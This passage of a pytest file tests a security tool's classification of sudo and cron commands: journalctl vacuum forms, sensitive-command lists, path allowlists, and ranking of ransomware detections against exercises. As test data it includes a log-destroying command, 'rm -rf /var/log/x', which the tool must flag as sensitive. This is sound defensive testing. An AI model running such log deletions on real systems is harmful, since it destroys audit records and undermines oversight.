    "/usr/bin/journalctl --rotate --vacuum-time=14d", "/usr/bin/journalctl --vacuum-time=14d --rotate",
    "/usr/bin/journalctl --vacuum-time=14d --vacuum-size=500M --vacuum-files=5 --rotate",
])
def test_journalctls_narrow_form_at_its_floor_has_a_motif(command):
    assert gx.motif_of(_line(CRON, command, account="admin")) is not None


@pytest.mark.parametrize("listed", ["journalctl", "VACUUM-TIME", "14d"])
def test_the_clients_sensitive_list_still_holds_journalctls_narrow_form(listed, monkeypatch):
    """`expected_sudo.sensitive_commands` names the command: no motif, « logs » aside or not (PRT3c)."""
    cfg = SimpleNamespace(expected_sudo=SimpleNamespace(sensitive_commands=[listed]))
    monkeypatch.setattr("glorfindel.config.load_glorfindel_config", lambda *a, **k: cfg)
    assert gx.motif_of(_line(CRON, "/usr/bin/journalctl --vacuum-time=14d")) is None


def test_logs_is_set_aside_for_journalctls_narrow_form_only_adm1s_cards_unchanged():
    """The motif's reading only: any other line of « logs » stays sensitive, and ADM1's card still says « logs »."""
    from glorfindel import expected_sudo
    assert not gx._sensitive("/usr/bin/journalctl --vacuum-time=14d")
    for command in ("/usr/bin/rm -rf /var/log/x", "/usr/bin/journalctl --vacuum-time=1s",
                    "/usr/bin/journalctl --vacuum-time=14d --file=/srv/x", "/usr/sbin/journalctl --vacuum-time=14d"):
        assert gx._sensitive(command), command
    assert expected_sudo.sensitive("/usr/bin/journalctl --vacuum-time=14d") == "logs"


def test_the_program_word_keeps_its_directories_bin_and_sbin_stay_programs():
    """The program's word is held by PROGRAM_DIRS, never by allowed_path: /bin and /sbin refused as arguments, their
    programs still admitted (review of PRT3, tour 5)."""
    from glorfindel.gate_allowlist import admitted, allowed_path
    assert not allowed_path("/bin/tar") and not allowed_path("/sbin")
    for command in ("/bin/tar czf /var/backups/a.tgz /srv", "/bin/cat /srv/x", "/bin/gzip /var/backups/a.tar"):
        assert admitted(command), command
    assert gx.motif_of(_line("PWD=/var/backups ; USER=root ; ", "/bin/tar czf /var/backups/vm-01-20261127.tgz /srv"))


@pytest.mark.parametrize("command", [
    "/usr/bin/tar czf /srv/backup/vm-01-20261127.tgz /srv/data", "/usr/bin/cat /srv",
    "/usr/bin/tar czf /var/backups/vm-01-20261127.tgz /srv", "/usr/bin/cp /srv/x /backup/x", "/usr/bin/cp /srv/x /backups/x",
    "/usr/bin/cp /srv/x /data/x", "/usr/bin/rsync -a /mnt/nas/ /var/backups/nas/", "/usr/bin/cp /media/usb/x /srv/x",
])
def test_a_path_under_an_allowed_root_has_a_motif(command):
    """The paths in an allowlist too (decision of Driver, after Jonathan's « une liste blanche »): only under
    ALLOWED_ROOTS; the root itself or root/… — never a sibling that only starts alike."""
    from glorfindel.gate_allowlist import ALLOWED_ROOTS, allowed_path
    assert gx.motif_of(_line("PWD=/var/backups ; USER=root ; ", command)) is not None, command
    assert all(allowed_path(r) for r in ALLOWED_ROOTS)
    assert not any(allowed_path(p) for p in ("/", "/var", "/var/lib", "/opt", "/srvx", "/mntfoo", "/var/backupsx"))


def _exercise(data: dict) -> dict:
    """A detection of an exercise, as PRT3b's tests mark it (`exercise_of` reads the context's word here)."""
    return {**data, "context": {**data["context"], "src": "exercise"}}


def test_an_exercise_is_never_ranked_it_keeps_its_lane_and_its_part_the_real_keeps_its_order(monkeypatch):
    """PRT3 with PRT3b: the order ranks the real graves only. An exercise that waits never enters the waiting ones,
    never holds a real one back, and a real grave is never held behind it."""
    monkeypatch.setattr(dq, "exercise_of", lambda data: (data.get("context") or {}).get("src") == "exercise")
    clock = _Clock()
    gate = DecisionGate(clock=clock)
    # Three real graves in flight take nine calls of the ten: the low class's room is empty, so an exercise passes
    # its part (PRT3b) and meets the ceiling itself — where the order of PRT3 would rank it, and must not.
    flight = [(_ransomware(vm=_vm(f"vm-real-{i}")), (1, 0)) for i in (5, 6, 7)]
    flight = [(data, gate.admit(data, order=order)[2]) for data, order in flight]
    assert all(ticket for _, ticket in flight)                                       # in flight
    real = _ransomware(vm=_vm("vm-real-2"))
    exercise = _exercise(_ransomware(vm=_vm("vm-ex-1")))
    assert gate.admit(real, order=(1, 0))[0] == "wait"              # the ceiling: the real one is ranked
    assert gate.admit(exercise, order=(1, 1))[0] == "wait"          # and the exercise waits in its lane
    assert list(gate._waiting) == [gate._ident(real)]               # never among the waiting ones
    for data, ticket in flight:                                      # they end, no call made: the room comes back
        gate.spent(data, {"signal": data}, ticket)
    clock.t += dq.IN_FLIGHT_RECHECK_S                                # the real one due back now
    kind, _why, _ticket = gate.admit(exercise, order=(1, 1))         # ranked behind the real, were it ranked
    assert kind != "order"                                           # never ranked, whatever its order
    kind, _why, ticket = gate.admit(real, order=(1, 0))
    assert kind == "" and ticket                                     # never held behind the exercise
    # The real's part of PRT3b holds with the order: a real ordinary beside an exercise is never ranked.
    assert gate.admit(_sudo(vm=_vm("vm-low-9"), sid="9"))[0] != "order"
    assert gate.real_per_min == dq.real_calls_per_min(gate.per_min, gate.low_per_min)

